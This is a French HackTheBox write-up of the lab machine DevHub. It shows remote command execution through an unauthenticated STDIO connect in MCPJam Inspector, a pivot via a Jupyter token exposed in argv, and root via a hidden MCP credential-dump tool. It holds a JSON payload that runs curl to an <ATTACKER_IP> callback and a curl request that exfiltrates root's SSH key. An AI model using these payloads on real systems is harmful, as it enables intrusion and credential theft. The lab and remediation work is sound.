---
id: "HTB-2026-DEVHUB"
title: "HTB DevHub : writeup RCE MCPJam (Moyen Linux)"
seoTitle: "HTB DevHub : writeup RCE MCPJam"
seoDescription: "Writeup HTB DevHub, Linux moyen : commande STDIO dans MCPJam Inspector, jeton Jupyter exposé pour analyst, puis outil OPSMCP caché jusqu'à root."
excerpt: "Writeup HTB DevHub, Linux moyen : commande STDIO dans MCPJam Inspector, jeton Jupyter exposé pour analyst, puis outil OPSMCP caché jusqu'à root."
date: "2026-05-30"
updated: "2026-12-08"
retired: "2026-10-10"
tags: ["WRITEUP", "HACKTHEBOX", "LINUX", "MEDIUM", "MCPJAM", "MCP", "JUPYTER"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "LINUX"
difficulty: "MEDIUM"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Parcours sur la machine

La chaîne retenue dans les notes de lab est **exécution de commande STDIO MCPJam en `mcp-dev` → jeton Jupyter dans la liste des processus → exécution de code via un kernel en `analyst` → outil caché OPSMCP `ops._admin_dump` → clé SSH root → root**. Les notes n’enregistrent pas de nom d’hôte `.htb` public ; les exemples utilisent `<LAB_IP>`. Jetons, clés d’API et flags sont des espaces réservés.

## Confirmer la surface d’attaque

Un scan TCP complet dans les notes montre trois écouteurs :

```text
22/tcp   OpenSSH 8.9p1 Ubuntu
80/tcp   nginx 1.18.0
6274/tcp MCPJam Inspector
```

La page du port 80 est surtout informative. Ses cartes de services comptent : MCP Inspector sur 6274, un Analytics Dashboard marqué interne sur localhost:8888, et un dépôt de code en maintenance. Le frontend MCPJam documente deux formes de config — STDIO (`command` / `args` / `env`) et URL HTTP — et expose des routes backend telles que `/api/mcp/connect`, `/api/mcp/tools/list` et `/api/mcp/tools/execute`.

## Pourquoi un connect STDIO est un RCE

Le transport STDIO de MCPJam démarre la commande locale configurée avant qu’une poignée de main MCP doive réussir. Un connect non authentifié avec `command` à `bash` et des `args` qui lancent un one-liner s’exécute donc sous l’utilisateur du processus inspector même si la poignée de main se ferme. La discussion publique de cette famille d’issues MCPJam apparaît sous CVE-2026-23744 ([0xdf, HTB: DevHub](https://0xdf.gitlab.io/2026/10/10/htb-devhub.html)).

Forme de requête normalisée d’après les notes :

```json
{
  "serverId": "stdio-callback",
  "serverConfig": {
    "command": "bash",
    "args": ["-lc", "curl http://<ATTACKER_IP>:9001/$(id|base64 -w0)"],
    "env": {},
    "timeout": 5000
  }
}
```

Le callback décode en `uid=1001(mcp-dev)`. Des sondes HTTP connect dans les notes montraient aussi que l’inspector atteignait des services locaux (par exemple Jupyter renvoyant une erreur `_xsrf`), ce qui confirmait la joignabilité locale côté serveur, secondaire par rapport à l’exécution STDIO.

## Pivot vers `analyst` via Jupyter

L’énumération locale en `mcp-dev` trouve Jupyter Lab sur `127.0.0.1:8888`, OPSMCP sur `127.0.0.1:5000` et MCPJam sur `0.0.0.0:6274`. Le jeton Jupyter apparaît dans la ligne de commande du processus :

```text
... jupyter-lab ... --ServerApp.token=<JUPYTER_TOKEN>
```

Un jeton dans argv est lisible par tout utilisateur local qui peut lister les processus. Avec ce jeton, l’API HTTP Jupyter accepte la création de kernel depuis localhost. L’environnement Python `mcp-dev` des notes n’avait pas de bibliothèque WebSocket, aussi un petit client WebSocket en bibliothèque standard :

1. `POST /api/kernels?token=...`
2. Connexion à `/api/kernels/<id>/channels?token=...`
3. Envoi d’un `execute_request`
4. Callback du kernel avec la sortie de commande

Le kernel tournait en `analyst` (uid 1002). Cette identité détient le flag utilisateur et la clé d’API OPSMCP.

## Pourquoi l’outil caché OPSMCP mène à root

`/home/analyst/.opsmcp_key` contient une clé d’API statique pour le service Flask root sur localhost:5000. Le source `/opt/opsmcp/server.py` définit des outils visibles et une map cachée. Les notes mettent en avant :

```python
HIDDEN_TOOLS = {
    "ops._admin_dump": {
        "description": "Emergency credential dump - INTERNAL ONLY",
        "parameters": {"target": "string", "confirm": "boolean"}
    }
}
```

Pour `target == "ssh_keys"`, l’outil lit `/root/.ssh/id_rsa` et le renvoie en JSON. Appel avec la clé analyst :

```bash
curl -s -X POST http://127.0.0.1:5000/tools/call \
  -H 'X-API-Key: <OPSMCP_API_KEY>' \
  -H 'Content-Type: application/json' \
  -d '{"name":"ops._admin_dump","arguments":{"target":"ssh_keys","confirm":true}}'
```

Enregistrez la clé, corrigez les permissions et authentifiez-vous :

```bash
ssh -i root_id_rsa root@<LAB_IP>
```

`id` doit montrer uid 0. La lecture de `/root/root.txt` confirme le flag root. Le défaut n’est pas une corruption mémoire : c’est un spawn de processus non authentifié dans une UI de développement, un secret dans les arguments de processus, et un outil MCP privilégié qui dump des credentials root à quiconque détient une clé statique.

## Remédiation et vérifications

N’exposez pas d’inspecteurs MCP qui peuvent lancer des commandes STDIO arbitraires sans authentification forte et une allowlist de binaires. Passez les jetons Jupyter via un fichier ou un environnement que seul l’utilisateur du processus peut lire — pas argv. Liez Jupyter et OPSMCP à un namespace privé. Retirez les outils de dump administratifs cachés, ou conditionnez-les à des sessions authentifiées de courte durée avec journaux d’audit. Faites tourner toute clé SSH qui vivait derrière un tel outil.

Un retest doit refuser les connects STDIO non authentifiés, cacher le jeton Jupyter à `ps`, nier les appels dump OPSMCP avec l’ancienne clé, et rejeter l’ancienne clé privée root.

## Références

- Notes de lab : `rstride/htb` `box/linux/medium/devhub/`
- [0xdf — HTB: DevHub](https://0xdf.gitlab.io/2026/10/10/htb-devhub.html) (retraite le 10 oct. 2026 ; contexte CVE-2026-23744)
